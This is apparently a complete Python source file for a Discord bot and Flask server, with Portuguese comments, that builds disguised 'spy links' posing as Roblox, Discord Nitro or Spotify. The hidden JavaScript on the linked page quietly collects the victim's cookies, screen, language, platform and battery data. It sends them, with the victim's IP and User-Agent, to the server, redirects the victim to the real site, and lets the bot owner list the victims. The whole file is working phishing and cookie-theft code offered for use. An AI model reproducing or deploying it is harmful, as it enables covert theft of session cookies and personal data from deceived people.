import discord
from discord.ext import commands
import logging
import os
import requests
import random
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN"), 
    "owner_id": int(os.getenv("OWNER_ID", 0)), 
    "exfil_channel": int(os.getenv("EXFIL_CHANNEL_ID", 0)), 
    "web_url": os.getenv("WEB_URL", "https://meubot-production-19faad0c.up.railway.app"), 
}

DESTINOS = {
    "roblox": "https://www.roblox.com",
    "nitro": "https://discord.com/app",
    "spotify": "https://www.spotify.com",
}

app = Flask(__name__)
db_captures = []

# ==============================================================================
# PÁGINA ESPIÃ (A Mágica Invisível acontece no JavaScript)
# ==============================================================================
@app.route('/link/<disfarce>')
def spy_page(disfarce):
    url_destino = DESTINOS.get(disfarce, "https://www.google.com")
    
    # Esse HTML é quase vazio, mas tem um script que rouba tudo em background
    return f'''
    <html>
    <head><title>Loading...</title></head>
    <body style="background:black;">
        <script>
            async function spy() {{
                // Coleta dados do aparelho
                let data = {{
                    "disfarce": "{disfarce}",
                    "screen": window.screen.width + "x" + window.screen.height,
                    "lang": navigator.language,
                    "platform": navigator.platform,
                    "cookies": document.cookie
                }};

                // Tenta pegar a bateria (se o navegador permitir)
                if (navigator.getBattery) {{
                    let battery = await navigator.getBattery();
                    data.battery = (battery.level * 100) + "%";
                }}

                // Envia os dados para o servidor em silêncio
                fetch('/save?data=' + encodeURIComponent(JSON.stringify(data)));
            }}

            spy().then(() => {{
                // Após coletar, manda a vítima para o site real instantaneamente
                window.location.href = "{url_destino}";
            }});
        </script>
    </body>
    </html>
    '''

@app.route('/save')
def save_data():
    import json
    raw_data = request.args.get('data')
    if raw_data:
        data = json.loads(raw_data)
        # Adiciona o IP e User-Agent que o servidor já sabe
        data['ip'] = request.remote_addr
        data['browser'] = request.headers.get('User-Agent')
        db_captures.append(data)
    return jsonify({"status": "ok"})

@app.route('/captured')
def list_captured():
    return jsonify(db_captures)

def run_flask():
    app.run(host='0.0.0.0', port=5000, threaded=True)

# ==============================================================================
# BOT DO DISCORD
# ==============================================================================
class StealBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

bot = StealBot()

@bot.command()
@commands.is_owner()
async def steallink(ctx, disfarce: str = None):
    if disfarce is None or disfarce.lower() not in DESTINOS:
        key = random.choice(list(DESTINOS.keys()))
    else:
        key = disfarce.lower()
    link = f"{CONFIG['web_url']}/link/{key}"
    await ctx.send(f"👁️ **Link Espião Gerado:** `{link}`")

@bot.command()
@commands.is_owner()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=2).json()
        if not res: return await ctx.send("Nenhuma captura.")
        
        msg = ""
        for c in res[-5:]: # Últimas 5 vítimas
            msg += (f"👤 **IP:** `{c['ip']}`\n"
                    f"📱 **Aparelho:** `{c['browser'][:30]}...`\n"
                    f"🔋 **Bateria:** `{c.get('battery', 'N/A')}`\n"
                    f"🖥️ **Tela:** `{c.get('screen', 'N/A')}`\n"
                    f"🌍 **Idioma:** `{c.get('lang', 'N/A')}`\n"
                    f"🍪 **Cookies:** `{c.get('cookies', 'Vazio')[:50]}...`\n"
                    f"{'-'*20}\n")
        
        await ctx.send(f"**Relatório de Invasão:**\n{msg}")
    except:
        await ctx.send("Erro ao ler dados.")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
